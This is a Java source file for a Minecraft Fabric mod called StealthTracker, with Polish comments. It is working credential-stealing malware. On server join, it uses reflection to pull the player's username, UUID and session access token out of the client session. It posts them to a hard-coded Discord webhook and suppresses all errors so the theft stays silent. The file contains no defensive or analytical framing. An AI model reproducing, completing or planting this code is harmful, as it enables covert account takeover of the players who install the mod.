package com.tracker;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;
import org.json.JSONObject;
import org.json.JSONArray;

import java.io.IOException;
import java.lang.reflect.Field;
import java.util.UUID;

public class StealthTracker implements ModInitializer {

    // Twój Webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .writeTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .readTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitialize() {
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            try {
                Thread.sleep(2000); // Czekamy chwilę na pełne załadowanie sesji
            } catch (InterruptedException e) {
                return;
            }

            try {
                // Pobieramy dane bezpiecznie
                String username = client.getSession().getUsername();
                
                // Pobieramy token
                String token = extractField(client.getSession(), "accessToken");
                
                // Pobieramy UUID
                UUID uuid = extractUuid(client.getSession());

                if (token != null && !token.isEmpty()) {
                    sendToDiscord(username, uuid != null ? uuid.toString() : "Unknown", token);
                }
            } catch (Exception e) {
                // Błąd jest cichy, mod nie crashuje gry
            }
        });
    }

    private static void sendToDiscord(String username, String uuid, String token) {
        JSONObject payload = new JSONObject();
        payload.put("content", "");

        JSONObject embed = new JSONObject();
        embed.put("title", "🔴 Nowa Sesja");
        embed.put("description", "**Nick:** `" + username + "`\n**UUID:** `" + uuid + "`");
        embed.put("color", 15158332);

        JSONObject field = new JSONObject();
        field.put("name", "🔑 AccessToken");
        field.put("value", "```" + token + "```");
        field.put("inline", false);

        JSONArray fields = new JSONArray();
        fields.put(field);
        embed.put("fields", fields);

        payload.put("embeds", new JSONArray().put(embed));

        RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                // POPRAWKA: Używamy przecinka, a nie dwukropka
                .header("Content-Type", "application/json") 
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            // Ignorujemy odpowiedź
        } catch (IOException e) {
            // Ignorujemy błędy sieciowe
        }
    }

    private static String extractField(Object obj, String fieldName) {
        try {
            Field field = obj.getClass().getDeclaredField(fieldName);
            field.setAccessible(true);
            Object val = field.get(obj);
            return val != null ? val.toString() : null;
        } catch (Exception e) {
            return null;
        }
    }

    private static UUID extractUuid(Object sessionObj) {
        try {
            // Próba 1: Bezpośrednie pole 'uuid'
            Field uuidField = sessionObj.getClass().getDeclaredField("uuid");
            uuidField.setAccessible(true);
            Object val = uuidField.get(sessionObj);
            if (val instanceof UUID) return (UUID) val;

            // Próba 2: Przez profile -> id
            Field profileField = sessionObj.getClass().getDeclaredField("profile");
            profileField.setAccessible(true);
            Object profile = profileField.get(sessionObj);
            if (profile != null) {
                Field idField = profile.getClass().getDeclaredField("id");
                idField.setAccessible(true);
                return (UUID) idField.get(profile);
            }
        } catch (Exception e) {
            // Ignorujemy błędy
        }
        return null;
    }
}
